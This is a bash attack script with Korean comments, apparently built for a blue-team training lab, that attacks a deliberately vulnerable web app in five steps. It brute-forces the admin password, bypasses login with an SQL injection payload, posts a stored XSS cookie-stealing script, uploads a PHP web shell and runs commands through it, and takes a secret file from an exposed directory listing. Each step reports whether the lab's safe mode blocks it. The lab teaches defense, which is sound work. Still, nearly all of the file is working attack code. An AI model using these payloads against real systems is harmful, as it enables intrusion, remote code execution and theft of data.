#!/usr/bin/env bash
# Blue Team Quest - 공격 대상 웹앱 자동 공격 스크립트 (Kali에서 실행)
# 5개 취약점을 순서대로 공격하고 플래그를 수집한다.
# 내부 IP는 저장소에 두지 않으므로 대상 주소는 인자로 받는다.
#   사용법: ./attack.sh http://<target-ip>
set -uo pipefail

TARGET="${1:?사용법: $0 http://<target-ip>}"
JAR="$(mktemp)"
trap 'rm -f "$JAR"' EXIT

pass() { echo "  [+] $1"; }
info() { echo; echo "[*] $1"; }

# 로그인 헬퍼: 쿠키 저장, 성공 시 302(대시보드 리다이렉트) 반환
login() {
    curl -s -c "$JAR" -b "$JAR" \
         --data-urlencode "username=$1" --data-urlencode "password=$2" \
         -o /dev/null -w '%{http_code}' "$TARGET/login.php"
}
get_flag() { grep -o 'FLAG{[^}]*}' | head -n1; }

echo "=== Blue Team Quest 자동 공격 — 대상: $TARGET ==="

# ── 1) 약한 로그인 (무차별 대입) ──────────────────────────
info "1. 약한 로그인 — admin 비밀번호 무차별 대입"
: > "$JAR"
# 정답(admin123)을 오답 5개 뒤에 둬서 두 모드를 모두 시연:
#  - 취약 모드: 잠금 없음 -> 끝까지 시도해 성공
#  - 안전 모드: 5회 실패 후 계정 잠금 -> 정답에 도달하기 전에 차단
got=0
for pw in 123456 password admin qwerty letmein root admin123; do
    echo "      시도: admin / $pw"
    if [ "$(login admin "$pw")" = "302" ]; then
        flag=$(curl -s -b "$JAR" "$TARGET/dashboard.php" | get_flag)
        pass "성공 (admin:$pw) → ${flag:-플래그 없음(안전 모드)}"
        got=1; break
    fi
done
[ "$got" = 0 ] && pass "로그인 실패 — 5회 실패 후 계정 잠금(안전 모드 방어)"

# ── 2) SQL 인젝션 (인증 우회) ─────────────────────────────
info "2. SQL 인젝션 — 인증 우회 (admin' -- )"
: > "$JAR"
login "admin' -- " "anything" >/dev/null
flag=$(curl -s -b "$JAR" "$TARGET/dashboard.php" | get_flag)
if [ -n "$flag" ]; then pass "성공 → $flag"; else pass "차단됨(안전 모드)"; fi

# ── 3) 저장형 XSS (쿠키 탈취) ─────────────────────────────
info "3. 저장형 XSS — 악성 글 저장 + 쿠키 탈취"
: > "$JAR"
# #1이 admin을 잠글 수 있으므로(안전 모드), 세션만 필요한 공격은 다른 계정 사용
login alice password1 >/dev/null
# 실제 저장형 XSS 페이로드를 게시 (브라우저에서 열면 실행됨)
curl -s -b "$JAR" -c "$JAR" --data-urlencode "title=notice" \
     --data-urlencode "body=<script>alert(document.cookie)</script>" \
     -o /dev/null "$TARGET/write.php"
# XSS 스크립트가 훔칠 값 = HttpOnly 없는 btq_secret 쿠키 (취약 모드)
if grep -q 'btq_secret' "$JAR" && ! grep -q '#HttpOnly_.*btq_secret' "$JAR"; then
    flag=$(grep 'btq_secret' "$JAR" | get_flag)
    pass "성공 → HttpOnly 없는 쿠키 탈취 가능: $flag"
else
    pass "차단됨(안전 모드: 출력 이스케이프 + HttpOnly 쿠키)"
fi

# ── 4) 파일 업로드 (웹셸 RCE) ─────────────────────────────
info "4. 파일 업로드 — 웹셸 업로드 후 원격 명령 실행"
: > "$JAR"
login alice password1 >/dev/null
shell="$(mktemp --suffix=.php)"
echo '<?php system($_GET["c"]); ?>' > "$shell"
curl -s -b "$JAR" -F "title=photo" -F "body=x" \
     -F "attach=@$shell;filename=shell.php" -o /dev/null "$TARGET/write.php"
rm -f "$shell"
flag=$(curl -s -G "$TARGET/uploads/shell.php" \
            --data-urlencode "c=cat /opt/btq/flag_upload.txt" | get_flag)
if [ -n "$flag" ]; then pass "성공 → RCE로 플래그 획득: $flag"; else pass "차단됨(안전 모드: 확장자 거부 + PHP 실행 차단)"; fi

# ── 5) 디렉터리 노출 ──────────────────────────────────────
info "5. 디렉터리 노출 — uploads 목록에서 민감 파일 탈취"
if curl -s "$TARGET/uploads/" | grep -q 'secret_memo.txt'; then
    flag=$(curl -s "$TARGET/uploads/secret_memo.txt" | get_flag)
    pass "성공 → 목록 노출, secret_memo.txt 획득: $flag"
else
    pass "차단됨(안전 모드: 디렉터리 목록 403)"
fi

echo; echo "=== 공격 완료 ==="
